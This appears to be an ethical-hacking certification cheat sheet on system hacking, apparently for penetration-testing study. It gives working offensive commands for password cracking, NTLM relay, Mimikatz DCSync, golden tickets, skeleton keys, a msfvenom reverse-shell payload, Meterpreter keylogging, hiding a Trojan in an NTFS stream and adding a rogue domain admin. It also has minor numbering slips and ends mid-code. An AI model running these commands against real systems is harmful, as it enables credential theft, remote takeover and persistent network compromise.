# CEH Module 06 — System Hacking: Detailed Methodology Cheat Sheet

Source: CEH_Module_06_System_Hacking.pdf
Module: System Hacking (Module 6 of CEH v12/AI-enhanced edition)

---

## 1. GAINING ACCESS

### 1.1 Microsoft Authentication Mechanisms

| Mechanism | Description |
|-----------|-------------|
| **SAM Database** | Windows stores user accounts and passwords in hashed format (one-way hash) at %SystemRoot%\system32\config\SAM, mounted under HKEY_LOCAL_MACHINE\SAM. Uses SYSKEY to partially encrypt password hashes. File is locked by kernel while Windows is running. |
| **NTLM Authentication** | Challenge/response strategy. Two protocols: NTLM authentication protocol and LAN Manager (LM) authentication protocol. Different hash methodologies store passwords in SAM. LM hash susceptible to cracking; blank in Vista+ (disabled by default). LM hash not calculated for passwords >14 characters. |
| **Kerberos Authentication** | Network authentication protocol using secret-key cryptography, mutual authentication, KDC (Authentication Server + Ticket-Granting Server), tickets (TGT for SSO). Protects against replay attacks and eavesdropping. |

### 1.2 Tools to Extract Password Hashes

| Tool | Source | Description |
|------|--------|-------------|
| pwdump7 | https://www.tarasco.org | Dumps LM and NTLM password hashes from SAM database. Extracts binary SAM and SYSTEM files. Can dump protected files and extract offline. Requires admin privileges. |
| Mimikatz | https://github.com | Extracts plaintext passwords, Kerberos tickets, NTLM hashes from LSASS memory. |
| DSInternals | https://github.com | — |
| hashcat | https://hashcat.net | Password cracking tool (brute-force, dictionary, mask attacks). |
| PyCrack | https://github.com | — |

> Note: Use of these tools requires administrative privileges on the remote system.

### 1.3 NTLM Authentication Process (Steps)
1. Client types username and password into logon window.
2. Windows hashes the password.
3. Client sends login request with domain name to domain controller.
4. Domain controller generates 16-byte random nonce, sends to client.
5. Client encrypts nonce with hash of user password, sends back.
6. Domain controller retrieves hash from SAM, encrypts nonce, compares values. Match = successful logon.

### 1.4 Kerberos Authentication Process
KDC (trusted third party) consists of AS and TGS. User gets TGT for post-authentication/SSO. Service tickets reach service through the client. No direct communication between application servers and KDC.

---

## 2. PASSWORD CRACKING

### 2.1 Classification of Password Attacks

| Type | Description | Techniques |
|------|-------------|------------|
| **Non-Electronic Attacks** | First attempt; no technical knowledge required | Social engineering, shoulder surfing, dumpster diving |
| **Active Online Attacks** | Attacker communicates with target machine | Password guessing, dictionary, brute-force, password spraying, mask attack, hash injection, LLMNR/NBT-NS poisoning, Trojans/spyware/keyloggers, internal monologue, Markov-chain, Kerberos password cracking, NTLM relay |
| **Passive Online Attacks** | No changes to system; passive monitoring | Wire sniffing, MITM, replay attacks |
| **Offline Attacks** | Recover cleartext passwords from hash dump | Rainbow tables, pre-computed hashes, distributed network attacks |

### 2.2 Non-Electronic Attacks

**Social Engineering:** Exploits human behavior; tricks people into breaking security procedures. Attacker disguises as user/system admin to obtain passwords.

**Shoulder Surfing:** Observing legitimate users enter passwords; effective in close proximity (e.g., checkout lines, PIN entry).

**Dumpster Diving:** Searching trash for discarded media with password files, manuals, reports, receipts, credit card numbers.

### 2.3 Active Online Attacks

#### 2.3.1 Dictionary Attack
Load dictionary file into cracking application; run against user accounts. Methods to improve success:
- Use multiple dictionaries (technical, foreign)
- String manipulation (anagrams)
- Tailor wordlists to target (names, dates, interests from social media)
- Incorporate breached passwords (password reuse)
- Letter-to-number/symbol substitution (e=3, i=1, o=0)
- Adjust wordlist to known password policy
- Avoid account lockouts (limit attempts/hour, distribute across IPs)
- Parallel processing across multiple machines

**Wordlist download:**
```bash
wget https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt
```

**John the Ripper workflow:**
```bash
# Step 2: Customize john.conf for required password format
# Step 3: Generate customized dictionary
john --wordlist=['/path_to/rockyou.txt'] --rules --stdout > ['/path_to/output_wordlist.txt']
# Step 4: Crack NTLM hashes
john --rules --wordlist=['/path_to/output_wordlist.txt'] --format=NT ['/path/to/ntlm_hashes.txt']
# Step 5: View cracked passwords
john --show ['/path/to/ntlm_hashes.txt']
```

#### 2.3.2 Brute-Force Attack
Try every combination of characters until password broken. Time-consuming; all passwords eventually found.

#### 2.3.3 Rule-based Attack
Used when attacker has some password information (type, length, number/symbol placement). Combines brute force, dictionary, syllable attacks.

#### 2.3.4 Hybrid Attack
Adds numbers/symbols to dictionary words (e.g., "system" → "system1", "system2").

#### 2.3.5 Syllable Attack
Used when passwords are not known words; combines dictionary with all possible combinations.

#### 2.3.6 Password Spraying Attack
Targets multiple accounts with one/small set of common passwords. Stays under lockout threshold. Ports: MSSQL (1433/TCP), SSH (22/TCP), FTP (21/TCP), SMB (445/TCP), Telnet (23/TCP), Kerberos (88/TCP).

**thc-hydra commands:**
```bash
hydra -l admin -p password ftp://localhost/
hydra -L default_logins.txt -p test ftp://localhost/
hydra -l admin -P common_passwords.txt ftp://localhost/
hydra -L logins.txt -P passwords.txt ftp://localhost/
```

**Additional spraying tools:** Metasploit, Rubeus, adfsbrute, CrackMapExec

#### 2.3.7 Mask Attack
Recovers passwords from hashes with specific character patterns based on known info.

**hashcat built-in charsets:**
- `?l` = lowercase, `?u` = uppercase, `?d` = digits, `?h` = lowercase hex, `?H` = uppercase hex, `?s` = space, `?a` = ?l?u?d?s, `?b` = 0x00-0xff

**Custom charset:** `-1 abcdefghijklmnopqrstuvwxyz0123456789`

**hashcat commands:**
```bash
# Crack 6-char passwords: first 3 lowercase, last 3 numbers (?l?l?l?d?d?d)
hashcat -a 3 -m 0 md5_hashes.txt ?l?l?l?d?d?d

# 8-char: first char upper/lower, last 4 digits, first two digits 19, remaining lowercase
hashcat -a 3 -m 0 md5_hashes.txt -1 ?l?u ?1?l?l?l19?d?d

# Unknown length 6-10, brute-force mode
hashcat -m 0 -a 3 -i --increment-min=6 --increment-max=10 53ab0dff8ecc7d5a18b4416d00568f02 ?l?l?l?l?l?l?l?l?l?l
```
- `-a` = attack mode (3 = brute-force), `-m` = hash type (0 = MD5)

#### 2.3.8 Password Guessing
Manual steps: Find valid user → Create possible password list → Rank high-to-low probability → Try each password.

**Manual Password-Cracking Algorithm (FOR loop):**
```cmd
[file: credentials.txt]
administrator ""
administrator password
administrator administrator

c:\>FOR /F "tokens=1,2*" %i in (credentials.txt)^
More? do net use \\victim.com\IPC$ %j /u:victim.com\%i^
More? 2>>nul^
More? && echo %time% %date% >> outfile.txt^
More? && echo \\victim.com acct: %i pass: %j >> outfile.txt
c:\>type outfile.txt
```

#### 2.3.9 Default Passwords
Online tools: fortypoundhead.com, cirt.net, routerpasswords.com, default-password.info, 192-168-1-1ip.mobi

#### 2.3.10 Trojans/Spyware/Keyloggers
Trojans mask as benign apps; spyware gathers info secretly; keyloggers record keystrokes and ship logs to attacker.

#### 2.3.11 Hash Injection / Pass-the-Hash (PtH)
Inject LM/NTLM hash into local session; authenticate to network resources. Works on any OS using NTLM/LM; Windows more vulnerable due to SSO.

**Techniques:** Compromise admin to capture cached hashes; dump SAM hashes; capture LM/NTLM challenge-response; retrieve credentials from lsass.exe.

**5 Steps:**
1. Compromise workstation/server via local/remote exploit.
2. Extract stored hashes using Mimikatz; find domain admin hash.
3. Use Mimikatz to place hash in local lsass.exe; log on to domain controller.
4. Extract all hashes from Active Directory database; compromise any domain account.

#### 2.3.12 LLMNR/NBT-NS Poisoning
LLMNR (UDP 5355) and NBT-NS (UDP 137) respond to unauthenticated UDP broadcasts when DNS fails. Attacker listens and pretends to be target host; captures NTLMv2 hash; cracks offline with hashcat/John.

**Steps:**
1. User requests `\\DtaServr` (typo).
2. Server doesn't know host.
3. User broadcasts LLMNR/NBT-NS for `\\DtaServr`.
4. Attacker replies as `\\DataServer`, accepts NTLMv2 hash, returns error.

**Responder command:**
```bash
./Responder -I eth0
```

**Additional tools:** Responder, Metasploit

**Detection tools:** Vindicate, Respounder, got-responded

#### 2.3.13 Internal Monologue Attack
Uses SSPI from user-mode app to invoke NTLM authentication package locally; avoids Credential Guard/AV.

**Steps:**
1. Disable NetNTLMv1 security controls (modify LMCompatibilityLevel, NTLMMinClientSec, RestrictSendingNTLMTraffic).
2. Extract non-network logon tokens from active processes to masquerade as users.
3. Interact with NTLM SSP locally for each masqueraded user to obtain NetNTLMv1 response.
4. Restore registry values.
5. Use rainbow tables to crack NTLM hash.
6. Use cracked hashes for system-level access.

#### 2.3.14 Cracking Kerberos Password

**AS-REP Roasting (Cracking TGT):** Targets accounts with "Do not require Kerberos preauthentication". Request TGT without password; DC returns encrypted TGT (AS-REP) encrypted with user's password hash; crack offline.

**Prerequisites:** No preauthentication, DC access, optional domain account.

**Methodology:**
1. Scan AD for accounts without preauthentication required.
2. Send AS request to DC for each account.
3. Extract TGT from AS-REP using GetNPUsers.py or Rubeus.
4. Crack encrypted TGT offline with hashcat or John the Ripper.

**Kerberoasting (Cracking TGS):** Target service account TGS tickets encrypted with service account password hash (RC4). Any domain user can request TGS for SPNs.

**Methodology:**
1. Authenticate with legitimate user account to obtain TGT.
2. Use TGT to request TGS tickets for service accounts.
3. Extract TGS tickets from memory using Rubeus.
4. Offline brute-force with hashcat or John the Ripper.

**Pass-the-Ticket Attack:** Authenticate using Kerberos tickets without password. Silver Tickets (specific service), Golden Tickets (domain-wide, uses KRBTGT NTLM hash). Tools: Mimikatz, Rubeus, Windows Credentials Editor.

**NTLM Relay Attack:** Intercept and relay NTLM auth requests between client and server.

**Steps:**
```bash
# Step 1: Run Responder
./Responder -I eth0

# Step 2: Run ntlmrelayx
impacket-ntlmrelayx.py -of ['/path_to/SAM-NTLMv2dump file'] -tf ['/path_to/relaytargets'] -smb2support
```

#### 2.3.14 Other Active Online Attacks
- **Combinator Attack:** Combine two dictionaries (100 × 70 = 7000 words); use hashcat.
- **Fingerprint Attack:** Break passphrase into character combinations; brute-force leaked hash DB.
- **PRINCE Attack:** Single dictionary, build chains of combined words (1 to n words).
- **Toggle-Case Attack:** All upper/lower combinations of dictionary words.
- **Markov-Chain Attack:** Split passwords into 2-3 char syllables; build new alphabet; dictionary attack.
- **GPU-based Attack:** Malware accesses browser OpenGL API to spy on password fields.

### 2.4 Passive Online Attacks
- **Wire Sniffing:** Capture packets to get credentials (email, SMB, FTP, rlogin, SQL).
- **MITM/Replay Attacks:** Intercept communication; replay captured packets/auth tokens.

### 2.5 Offline Attacks

**Rainbow Table Attack:** Precomputed table of passwords and hashes; time-memory trade-off.

**rtgen command (RainbowCrack):**
```bash
rtgen hash_algorithm charset plaintext_len_min plaintext_len_max table_index chain_len chain_num part_index
```

**Distributed Network Attack (DNA):** Uses unused processing power of network machines. Tool: Exterro Password Recovery Toolkit (PRTK).

### 2.6 Password Recovery Tools
- Elcomsoft Distributed Password Recovery (https://www.elcomsoft.com)
- Passware Kit Forensic, hashcat, PCUnlocker, Lazesoft Recover My Password, Passper WinSenior

### 2.7 Password-Cracking Tools
- L0phtCrack (dictionary, hybrid, rainbow table, brute-force)
- THC-Hydra
- RainbowCrack
- hashID, Patator, brutus, BruteX, Secure Shell Bruteforcer

### 2.8 Password Salting
Random strings added to password before hashing; defeats pre-computed hash attacks.

---

## 3. VULNERABILITY EXPLOITATION

### 3.1 Steps Involved in Exploiting Vulnerabilities
1. Identify the Vulnerability (footprinting, scanning, enumeration, vulnerability analysis; Exploit-DB, Packet Storm)
2. Determine the Risk Associated with the Vulnerability
3. Determine the Capability of the Vulnerability
4. Develop the Exploit (Exploit-DB or Metasploit)
5. Select Method for Delivering — Local or Remote
6. Generate and Deliver the Payload (Metasploit; shellcode establishes remote shell)
7. Gain Remote Access

### 3.2 Proof-of-Concept (PoC) Development
Process: identification, exploitation, demonstration, documentation.

### 3.3 Exploit Sites
- Exploit Database (https://www.exploit-db.com)
- VulDB (https://vuldb.com)
- OSV (https://osv.dev)
- MITRE CVE (https://www.cve.org)

### 3.4 Windows Exploit Suggester - Next Generation (WES-NG)
**Source:** https://github.com

**Steps:**
```bash
# Get system information
systeminfo > systeminfo.txt
systeminfo /S [Target IP Address]

# View vulnerabilities and suggested exploits
wes systeminfo.txt

# View vulnerabilities with available exploits
wes -e systeminfo.txt
```

### 3.5 Metasploit Framework
**Source:** https://www.metasploit.com

**Features:** Closed-loop validation, phishing simulations, social engineering, manual brute forcing, manual exploitation, evade defensive solutions.

**Metasploit Modules:**
- **Exploit Module:** Encapsulates single exploit. Steps: configure active exploit → verify options → select target → select payload → launch exploit.
- **Payload Module:** Singles (self-contained), Stagers (network connection), Stages (downloaded by stager).
- **Auxiliary Module:** Port scanning, DoS, fuzzing. `show auxiliary` to list; `run` or `exploit` to execute.
- **NOP Module:** Generate NOP sled. `msf > use x86/opty2` → `generate -t c 50`
- **Encoder Modules:** Obfuscate payloads to avoid AV/IDS detection.
- **Evasion Modules:** evasion/windows/windows_defender_exe, evasion/windows/antivirus_disable, evasion/unix/antivirus_disable
- **Post-exploitation Modules:** Windows Gather (enum_logged_on_users, credential_collector), Linux Gather (enum_configs, hashdump), Network Pivoting (autoroute, portproxy).

### 3.6 AI-Powered Vulnerability Exploitation Tools
- **Nebula** (https://github.com): AI for vulnerability management, NLP commands, command search engine.
- **DeepExploit** (https://github.com): Deep learning (A3C neural network) for automated vulnerability ID and exploitation via Metasploit.

---

## 4. BUFFER OVERFLOW

### 4.1 Types
- **Stack-Based:** Stack memory (EBP, ESP, EIP, ESI, EDI registers). Overflow overwrites EIP to redirect execution to malicious code.
- **Heap-Based:** Dynamic memory (malloc/free). Overwrites heap headers, pointers, vtables.

### 4.2 Windows Buffer Overflow Exploitation Steps
1. Perform spiking
2. Perform fuzzing
3. Identify the offset
4. Overwrite the EIP register
5. Identify bad characters
6. Identify the right module
7. Generate shellcode
8. Gain root access

**Prerequisites:** Install vulnerable server, run Immunity Debugger, attach server to debugger.

#### 4.2.1 Perform Spiking
```bash
# Step 1: Connect with Netcat
nc -nv [Target IP] [Target Port]

# Step 2: Send spike templates
generic_send_tcp [Target IP] [Target Port] spike_script SKIPVAR SKIPSTR
```

#### 4.2.2 Perform Fuzzing
Send large data to crash server and overwrite EIP. Python script increments buffer each loop iteration.

#### 4.2.3 Identify the Offset
```bash
# Generate random pattern
/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 10400

# Find offset of EIP bytes
/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -l 10400 -q 386F4337
```

#### 4.2.4 Overwrite the EIP Register
Python script with offset bytes to control EIP.

#### 4.2.5 Identify Bad Characters
Characters like `\x00` break shellcode. Build full char set and observe in Immunity Debugger ESP dump.

#### 4.2.6 Identify the Right Module
```bash
# In Immunity Debugger
!mona modules
!mona find -s "\xff\xe4" -m essfunc.dll

# Convert JMP ESP to hex
/usr/share/metasploit-framework/tools/exploit/nasm_shell.rb
```

Return address in Little Endian: `625011af` → `\xaf\x11\x50\x62`

#### 4.2.7 Generate Shellcode and Gain Shell Access
```bash
msfvenom -p windows/shell_reverse_tcp LHOST=[IP] LPORT=[port] EXITFUNC=thread -f c -a x86 -b "\x00"
nc -nvlp 4444
```
Then inject shellcode via Python script to overwrite EIP and gain shell.

### 4.3 Return-Oriented Programming (ROP)
Hijack control flow by reusing gadgets (instructions ending with RET). Bypasses code signing and DEP.

### 4.4 Bypassing ASLR and DEP

**Heap Spraying:** Flood heap with malicious code copies; overwrite pointers to heap; execute code.
1. Vulnerability identification
2. Filling heap space
3. Overwriting pointers to heap
4. Malicious code execution

**JIT Spraying:** Craft JavaScript with malicious payload; JIT compiler generates machine code; exploit JIT compiler vulnerabilities to redirect execution.

**Exploit Chaining:** Combine multiple exploits/vulnerabilities sequentially to compromise from root level.

---

## 5. PRIVILEGE ESCALATION

### 5.1 Types
- **Horizontal:** Access resources of same-level authorized user.
- **Vertical:** Access resources of higher-privilege user (administrator).

### 5.2 Privilege Escalation Using DLL Hijacking
Windows apps load DLL from app directory if no full path specified. Place malicious DLL in app directory.

**Tools:** Spartacus, DLLirant, ImpulsiveDLLHijack, PowerSploit

**Spartacus:** Automates DLL hijacking from SysInternals Process Monitor logs.

### 5.3 Privilege Escalation by Exploiting Vulnerabilities
Search Exploit Database, VulDB for OS/software exploits.

### 5.4 Privilege Escalation Using Dylib Hijacking (macOS)
Use DYLD_INSERT_LIBRARIES; place malicious dylib in loader search paths. Tool: Dylib Hijack Scanner.

### 5.5 Privilege Escalation Using Spectre and Meltdown
- **Spectre:** Trick processor into speculative execution to read restricted/out-of-bounds memory.
- **Meltdown:** Trick process into accessing out-of-bounds kernel/physical memory via cache side-channel.

### 5.6 Privilege Escalation Using Named Pipe Impersonation
Pipe server can impersonate client's security context. Create pipe server with fewer privileges; connect higher-privilege client. Use Metasploit `getsystem`.

### 5.7 Privilege Escalation by Exploiting Misconfigured Services

**Unquoted Service Paths:** Service executable paths with whitespace and no quotes; system searches path folders.

**Service Object Permissions:** Modify service attributes/binary path to malicious executable; add users to local admin.

**Unattended Installs:** Unattend.xml stores config and decoded passwords. Locations:
- C:\Windows\Panther\
- C:\Windows\Panther\UnattendGC\
- C:\Windows\System32\
- C:\Windows\System32\sysprep\

### 5.8 Pivoting and Relaying to Hack External Machines

**Pivoting Steps:**
1. Discover live hosts: `run post/windows/gather/arp_scanner RHOSTS [target subnet range]`
2. Set up routing: `background` → `route add [IP] [subnet mask] [session]`
3. Scan ports: `use auxiliary/scanner/portscan/tcp` → `set RHOSTS` → `set PORTS 1-1000` → `run`
4. Exploit vulnerable services (e.g., BypassUAC)

**Relaying Steps:**
1. Set up port forwarding via Meterpreter.
2. Access resources: `http://localhost:10080`, `ssh myadmin@localhost`

### 5.9 Privilege Escalation Using Misconfigured NFS
```bash
nmap -sV [Target IP]
sudo apt-get install nfs-common
showmount -e [Target IP]
mkdir /tmp/nfs
sudo mount -t nfs [Target IP]:/[Share] /tmp/nfs
cd /tmp/nfs
sudo cp /bin/bash .
ls -la
ssh -l [User] [Target IP]
```

### 5.10 Privilege Escalation by Bypassing UAC (Metasploit)
```bash
msf > use exploit/windows/local/bypassuac
msf > use exploit/windows/local/bypassuac_injection
msf > use exploit/windows/local/bypassuac_fodhelper
msf > use exploit/windows/local/bypassuac_eventvwr
msf > use exploit/windows/local/bypassuac_comhijack
```
After shell: `getsystem` and `getuid`.

### 5.11 Privilege Escalation by Abusing Boot/Logon Scripts
- **Windows Logon Script:** `HKEY_CURRENT_USER\Environment\UserInitMprLogonScript`
- **Mac Login Hook:** Executed as root.
- **Network Logon Scripts:** AD/GPO allocated scripts.
- **RC Scripts:** Unix rc.common, rc.local.
- **Startup Items (macOS):** /Library/StartupItems, StartupParameters.plist.

### 5.12 Privilege Escalation by Modifying Domain Policy
**Group Policy Modification:** `\[DOMAIN]\SYSVOL\[DOMAIN]\Policies\`
- `[GPO_PATH]\Machine\Preferences\ScheduledTasks\ScheduledTasks.xml`
- `[GPO_PATH]\MACHINE\Microsoft\Windows NT\SecEdit\GptTmpl.inf` (SeEnableDelegationPrivilege)

**Domain Trust Modification:** `nltest /domain_trusts`

### 5.13 DCSync Attack
Retrieve NTLM hashes from DC using directory replication.

**Access rights:** Replicating Directory Changes, Replicating Directory Changes All, Replicating Directory Changes in Filtered Set.

**Mimikatz command:**
```bash
mimikatz "lsadump::dcsync /domain:(domain name) /user:Administrator"
```

### 5.14 Privilege Escalation by Abusing ADCS
**Certipy commands:**
```bash
certipy find -u '[target user]@[domain name]' -p [password] -dc-ip [DC_IP] -vulnerable -enabled
grep ESC1 [output]
certipy req -u '[username]@foobar.com' -p '[PASSWORD]' -dc-ip '[ip]' -target '[domain]' -ca 'foobar-CA' -template '[template]' -upn '[UPN]'
```

### 5.15 Other Privilege Escalation Techniques
- **Access Token Manipulation:** `runas` command; steal/spoof tokens.
- **Parent PID Spoofing:** CreateProcess API with explicit PPID.
- **Application Shimming:** Shims in %WINDIR%\AppPatch\sysmain.sdb; RedirectEXE, InjectDLL.
- **Filesystem Permission Weakness:** Replace binaries with malicious ones.
- **Path Interception:** Unquoted paths, PATH env var misconfiguration, search order hijacking.
- **Abusing Accessibility Features:** Replace C:\Windows\System32\ binaries (osk.exe, Magnify.exe, Narrator.exe, DisplaySwitch.exe, AtBroker.exe, sethc.exe).
- **SID-History Injection:** Inject admin SID into user's SID-history.
- **COM Hijacking:** Tamper HKEY_CURRENT_USER\Software\Classes\CLSID\.
- **Scheduled Tasks (Windows):** at, schtasks.
- **Scheduled Tasks (Linux):** crontab at /etc/crontab.
  ```bash
  crontab [Filename]    crontab -l    crontab -r    crontab -e    crontab -u [User] -e
  ```
- **Launch Daemon (macOS):** /System/Library/LaunchDaemons, /Library/LaunchDaemons; launchctl.
- **Plist Modification (macOS):** /Library/Preferences, ~/Library/Preferences.
- **Setuid and Setgid:** Execute with owner/group privileges.
- **Web Shell:** Backdoor on web server.
- **Abusing Sudo Rights:** Overwrite /etc/sudoers or /etc/shadow.
- **Abusing SUID/SGID Permissions:**
  ```bash
  find / -perm -u=s -type f 2>/dev/null     # SUID
  find / -perm -g=s -type f 2>/dev/null     # SGID
  ```
  Binaries: nmap, vim, less, more, bash, cat, cp, echo, find, nano.
- **Kernel Exploits:**
  ```bash
  cat /etc/issue      # OS
  uname -a            # Kernel version
  cat /proc/version   # Architecture
  ```
  Search exploit-db.com; linprivchecker.py.
- **Abusing '.' in Path:** Place malicious executables in PATH directories.
- **Abusing Elevation Control on macOS:** AuthorizationExecuteWithPrivileges API.
- **Process Injection via ptrace:** PTRACE_SETREGS, PTRACE_POKETEXT/PTRACE_POKEDATA.
- **Abusing MSI:** Custom Actions run as NT AUTHORITY\SYSTEM.
- **Abusing WFP - NoFilter Attack:** Duplicate system access tokens via BfeRpcOpenToken.

### 5.16 Privilege Escalation Tools
- **BeRoot** (https://github.com): Check misconfigurations for escalation.
- **pwncat** (https://pwncat.readthedocs.io):
  ```bash
  pwncat$ escalate list
  pwncat$ escalate list -u root
  pwncat$ escalate run
  ```
- PowerSploit, Traitor, PEASS-ng, FullPowers

---

## 6. MAINTAINING ACCESS

### 6.1 Executing Applications
Malicious programs: Backdoors, Crackers, Keyloggers, Spyware.

### 6.2 Remote Code Execution Techniques
- Exploitation for Client Execution (web-browser, Office apps, third-party apps)
- Service Execution
- WMI (DCOM port 135, WinRM 5985/5986)
- WinRM

### 6.3 Tools for Executing Applications
Dameware Remote Support, Ninja, Pupy, PDQ Deploy, ManageEngine Endpoint Central, PsExec

### 6.4 Keylogger

**Types:**
- **Hardware:** PC/BIOS Embedded, Keylogger Keyboard, External (PS/2/USB, Acoustic/CAM, Bluetooth, Wi-Fi)
- **Software:** Application, Kernel/Rootkit/Device Driver, Hypervisor-Based, Form-Grabbing, JavaScript-Based, Memory-Injection

**Keylogger capabilities:** Record keystrokes, screenshots, window titles, websites, credentials, chat, email, clipboard, form submissions, persistence, encryption.

**Hardware keyloggers:** KeyGrabber (USB, PS/2, Nano Wi-Fi), KeyCarbon, Keyboard logger, KeyGhost, KEYKatcher.

**Software keyloggers (Windows):** Spyrix Personal Monitor, REFOG, All In One, Revealer Pro, NetBull, Spytector.

**Keyloggers (macOS):** Hoverwatch, Spyrix for Mac, CleverControl, FlexiSPY, KidLogger, Perfect Keylogger.

### 6.5 Remote Keylogger Attack Using Metasploit
```
getpid
migrate [PID]          # migrate to explorer.exe
keyscan_start          # start keylogging
keyscan_dump           # dump keystrokes
keyscan_stop           # stop keylogging
```

### 6.6 Spyware
Types: Desktop, Email, Internet, Child-Monitoring, Screen-Capturing, USB, Audio, Video, Print, Telephone/Cellphone, GPS.

**Spyware tools:** Spytech SpyAgent, Spyrix Personal Monitor.

**Anti-spyware:** SUPERAntiSpyware, Kaspersky, Webroot, Avast, MacScan, Malwarebytes.

---

## 7. ROOTKITS

### 7.1 Types
| Type | Description |
|------|-------------|
| Hypervisor-Level | Runs in Ring-1; hosts target OS as VM; intercepts hardware calls |
| Hardware/Firmware | Hides in hardware firmware (BIOS, hard drive, network card) |
| Kernel-Level | Runs in Ring-0; device drivers (Windows) or LKM (Linux) |
| Boot-Loader-Level (Bootkit) | Modifies/replaces boot loader; activates before OS |
| Application-Level/User-Mode | Runs in Ring-3; replaces app binaries or patches behavior |
| Library-Level | Patches/hooks system calls with backdoor versions |
| Memory Rootkit | Resides solely in RAM; no disk traces |

### 7.2 How Rootkits Work
System hooking, inline function hooking (kernel32.dll, ntdll.dll), DKOM (Direct Kernel Object Manipulation) — unlink processes from process list.

### 7.3 Popular Rootkits
- FudModule Rootkit (exploits appid.sys zero-day; DKOM)
- Fire Chili Rootkit (Log4Shell; kernel-level)
- CopperStealer, Syslogk, Stealthy Universal Rootkit, Reptile, CosmicStrand

### 7.4 Detecting Rootkits
- Integrity-Based (Tripwire, AIDE)
- Signature-Based
- Heuristic/Behavior-Based
- Runtime Execution Path Profiling
- Cross-View-Based
- Alternative Trusted Medium (boot from clean USB)
- Memory Dump Analysis
- Virtualization-Based Analysis

**Manual filesystem detection:**
```cmd
dir /s /b /ah       # hidden files
dir /s /b /a-h      # non-hidden files
# Compare with clean boot via WinMerge
```

**Manual registry detection:** Export hives from infected and clean systems; compare with WinMerge.

### 7.5 Popular Rootkits
FudModule, Fire Chili, CopperStealer, Syslogk, Stealthy Universal Rootkit, Reptile, CosmicStrand.

### 7.6 Anti-Rootkits
GMER, Stinger, Avast One, TDSSKiller, Malwarebytes Anti-Rootkit, AVG Rootkit Scanner.

---

## 8. NTFS DATA STREAMS (ADS)

### 8.1 Create NTFS Streams
Syntax: `filename.ext:alternateName`
```cmd
notepad myfile.txt:lion.txt
notepad myfile.txt:tiger.txt
notepad myfile.txt:lion.txt     # view stream
```

### 8.2 NTFS Stream Manipulation
```cmd
# Hide Trojan.exe in Readme.txt stream
type c:\Trojan.exe >c:\Readme.txt:Trojan.exe

# Create link to stream
mklink backdoor.exe Readme.txt:Trojan.exe

# Execute
backdoor.exe
```

### 8.3 NTFS Stream Detectors
Stream Armor, Stream Detector, GMER, ADS Scanner, Streams (Microsoft), AlternateStreamView, LADS.

---

## 9. STEGANOGRAPHY

### 9.1 Classification
- **Technical:** Invisible ink, microdots, computer-based (substitution, transform domain, spread spectrum, statistical, distortion, cover generation)
- **Linguistic:** Semagrams (visual, text), Open codes (jargon, covered ciphers/null, grille)

### 9.2 Types by Cover Medium
Image, Document, Folder, Video, Audio, Whitespace, Web, Spam/Email, Natural Text, Hidden OS, C++ Source-Code, Compressed Data.

### 9.3 Whitespace Steganography — Snow
```bash
snow [ -CQS ] [ -p passwd ] [ -l line-len ] [ -f file | -m message ] [ infile [ outfile ]]
```
- `-C` compress, `-Q` quiet, `-S` space report, `-p` password, `-l` line length, `-f` message file, `-m` message string.

### 9.4 Image Steganography
- **LSB Insertion:** Replace least significant bit of each pixel with message bit.
- **Masking and Filtering:** Adjust luminosity/opacity (JPEG).
- **Algorithms and Transformation:** DCT, FFT, Wavelet during compression.

**Image tools:** OpenStego, StegOnline, Coagula, SSuite Picsel, CryptaPix.

### 9.5 Document Steganography
**Tools:** StegoStick, StegJ, Office XML, SNOW, Data Stash.

### 9.6 Video Steganography
DCT manipulation. Tools: OmniHide Pro, RT Steganography, StegoStick, OpenPuff, MSU StegoVideo.

### 9.7 Audio Steganography
Methods: Echo Data Hiding, Spread Spectrum (DSSS/FHSS), LSB Coding, Tone Insertion, Phase Encoding.

**Tools:** DeepSound, BitCrypt, StegoStick, MP3Stego, QuickCrypto, spectrology.

### 9.8 Folder Steganography
Tools: GiliSoft File Lock Pro, Folder Lock, Hide Folders 5, InvisibleSecrets, QuickCrypto.

### 9.9 Spam/Email Steganography
**Tool:** Spam Mimic (https://www.spammimic.com)

### 9.10 Steganalysis
Detect hidden information. Attack types: stego-only, known-stego, known-message, known-cover, chosen-message, chosen-stego, chi-square, distinguishing statistical, blind classifier.

**Detection:**
- **Text:** Unusual patterns, extra spaces, invisible characters.
- **Image:** Size/format/timestamp/color palette changes, noise, LSB statistical analysis.
- **Audio:** LSB modifications, inaudible frequency scanning.
- **Video:** Combination of image + audio methods.

**Detection tools:** zsteg, StegoVeritas, Stegextract, StegoHunt MP, Steganography Studio, Virtual Steganographic Laboratory (VSL).

---

## 10. ESTABLISHING PERSISTENCE

### 10.1 Windows Sticky Keys
Metasploit `sticky_keys` module. Press Shift 5 times → Command Prompt with system access.

### 10.2 Boot/Logon Autostart Execution
- **Registry Run Keys:** `winPEASx64.exe quiet applicationinfo`
- **Startup Folder:** `icacls "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup"`, `accesschk.exe /accepteula "..."`

### 10.3 Domain Dominance
Techniques: Remote code execution, DPAPI abuse, malicious replication, skeleton key, golden ticket, silver ticket.

**RCE via WMI:**
```cmd
wmic /node:[DCName] process call create "net user /add PiratedProcess Du^^Y01"
PsExec.exe \[DCName] -accepteula net localgroup "Admins" PiratedProcess /add
```

**DPAPI Abuse:**
```bash
dpapi::masterkey /in:"C:\Users\...\Protect\...\..." /sid:S-1-5-21-... /password:******* /protected
sekurlsa::dpapi
lsadump::backupkeys /system:dc01.offense.local /export
```

**Malicious Replication (DCSync):**
```powershell
Invoke-Mimikatz -command '"lsadump::dcsync /domain:[Target] /user:[krbtgt]\[User]"'
```

**Skeleton Key:**
```bash
Invoke-Mimikatz -Command '"privilege::debug" "misc::skeleton"' -[DC name]
Empire: powershell/persistence/misc/skeleton_key
```

**Golden Ticket:**
```bash
lsadump::dcsync /domain:domain name /user:krbtgt
kerberos::golden /domain:domain name /sid:SID /rc4:KRBTGT hash /id:value /user:username
```

**Silver Ticket:** Forge TGS using service account NTLM hash; Mimikatz.

**AdminSDHolder Persistence:**
```powershell
Add-ObjectAcl -TargetADSprefix 'CN=AdminSDHolder,CN=System' -PrincipalSamAccountName Martin -Verbose -Rights All
Get-ObjectAcl -SamAccountName "Martin" -ResolveGUIDs
REG ADD HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\NTDS\Parameters /V AdminSDProtectFrequency /T REG_DWORD /F /D 300
net group "Domain Admins" Martin /add /domain
